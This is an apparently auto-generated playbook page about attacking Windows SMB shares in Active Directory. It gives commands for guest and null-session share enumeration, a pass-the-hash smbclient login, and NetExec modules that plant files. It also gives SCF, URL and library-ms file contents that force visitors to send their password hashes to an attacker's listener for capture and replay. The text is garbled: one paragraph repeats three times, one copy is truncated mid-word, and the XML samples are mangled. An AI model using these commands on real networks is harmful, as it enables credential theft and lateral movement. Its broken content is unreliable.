# Internal - Shares

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-365D2EEBA78EE15D`
> Repository: swisskyrepo/InternalAllTheThings
> Original path: docs/active-directory/internal-shares.md
> Source: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/internal-shares.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Some shares can be accessible without authentication, explore them to find some juicy files Pennyw0rth/NetExec - The Network Execution Tool nxc smb {target_ip} -u guest -p '' -M spider_plus nxc smb {target_ip} -u guest -p '' --get-file \\info.txt.txt infos.txt.txt --share OPENSHARE ShawnDEvans/smbmap - a handy SMB enumeration tool smbmap -H {target_ip} # null session smbmap -H {target_ip} -r PATH # recursive listing smbmap -H {target_ip} -u invaliduser # guest smb session smbmap -H {target_ip} -d "DOMAIN.LOCAL" -u "USERNAME" -p "Password123*" byt3bl33d3r/pth-smbclient from path-toolkit pth-smbclient -U "AD/ADMINISTRATOR%aad3b435b51404eeaad3b435b51404ee:2[...]A" //{target_ip}/Share pth-smbclient

## Concept

Some shares can be accessible without authentication, explore them to find some juicy files Pennyw0rth/NetExec - The Network Execution Tool nxc smb {target_ip} -u guest -p '' -M spider_plus nxc smb {target_ip} -u guest -p '' --get-file \\info.txt.txt infos.txt.txt --share OPENSHARE ShawnDEvans/smbmap - a handy SMB enumeration tool smbmap -H {target_ip} # null session smbmap -H {target_ip} -r PATH # recursive listing smbmap -H {target_ip} -u invaliduser # guest smb session smbmap -H {target_ip} -d "DOMAIN.LOCAL" -u "USERNAME" -p "Password123*" byt3bl33d3r/pth-smbclient from path-toolkit pth-smbclient -U "AD/ADMINISTRATOR%aad3b435b51404eeaad3b435b51404ee:2[...]A" //{target_ip}/Share pth-smbclient

## Objective

Some shares can be accessible without authentication, explore them to find some juicy files Pennyw0rth/NetExec - The Network Execution Tool nxc smb {target_ip} -u guest -p '' -M spider_plus nxc smb {target_ip} -u guest -p '' --get-file \\info.txt.txt infos.txt.txt --share OPENSHARE ShawnDEvans/smbmap - a handy SMB enumeration tool smbmap -H {target_ip} # null session smbmap -H {target_ip} -r PATH # recursive listing smbmap -H {target_ip} -u invaliduser # guest smb session smbmap -H {target_ip} -d "DOMAIN.LOCAL" -u "USERNAME" -p "Password123*" byt3bl33d3r/pth-smbclient from path-toolkit pth-smbclient -U "AD/ADMINISTRATOR%aad3b435b51404eeaad3b435b51404ee:2[...]A" //{target_ip}/Share pth-smbcli

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- WRITE Permission
- SCF Files
- URL Files
- Windows Library Files

## Tools

file, smbclient, crackmapexec, impacket, responder

## Phases

### analysis: WRITE Permission

Write SCF and URL files on a writeable share to farm for user's hashes and eventually replay them. Theses attacks can be automated with Farmer.exe and Crop.exe

```bash
# Farmer to receive auth
farmer.exe  [seconds] [output]
farmer.exe 8888 0 c:\windows\temp\test.tmp # undefinitely
farmer.exe 8888 60 # one minute

# Crop can be used to create various file types that will trigger SMB/WebDAV connections for poisoning file shares during hash collection attacks
crop.exe     [options]
Crop.exe \\\\fileserver\\common mdsec.url \\\\workstation@8888\\mdsec.ico
Crop.exe \\\\fileserver\\common mdsec.library-ms \\\\workstation@8888\\mdsec
```

### analysis: SCF Files

Drop the following @something.scf file inside a share and start listening with Responder : responder -wrf --lm -v -I eth0 Using netexec:

```bash
netexec smb {target_ip} -u username -p password -M scuffy -o NAME=WORK SERVER=IP_RESPONDER #scf
netexec smb {target_ip} -u username -p password -M slinky -o NAME=WORK SERVER=IP_RESPONDER #lnk
netexec smb {target_ip} -u username -p password -M slinky -o NAME=WORK SERVER=IP_RESPONDER CLEANUP
```

**Expected:** [Shell]
Command=2
IconFile=\\{target_ip}\Share\test.ico
[Taskbar]
Command=ToggleDesktop

### analysis: URL Files

This attack also works with .url files and responder -I eth0 -v.

**Expected:** [InternetShortcut]
URL=whatever
WorkingDirectory=whatever
IconFile=\\{target_ip}\%USERNAME%.icon
IconIndex=1

### analysis: Windows Library Files

Windows Library Files (.library-ms)

Documented artifact:

">
  @windows.storage.dll,-34582
  6
  true
  imageres.dll,-1003
  
    {7d49d726-3c21-4f05-99aa-fdc2c9474656}
  
  
    
      true
      false
      
        \\\\workstation@8888\\folder

### analysis: Windows Search Connectors Files

Windows Search Connectors (.searchConnector-ms)

Documented artifact:

">
    imageres.dll,-1002
    Microsoft Outlook
    false
    true
    \\\\workstation@8888\\folder.ico
    
        {91475FE5-586B-4EBA-8D75-D17434B8CDF6}
    
    
        \\\\workstation@8888\\folder

## Source

- Repository: `swisskyrepo/InternalAllTheThings`
- Path: `docs/active-directory/internal-shares.md`
- Commit: `203bb0c0b290bf7c9158c32d43523b8d66f292c1`
- URL: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/internal-shares.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
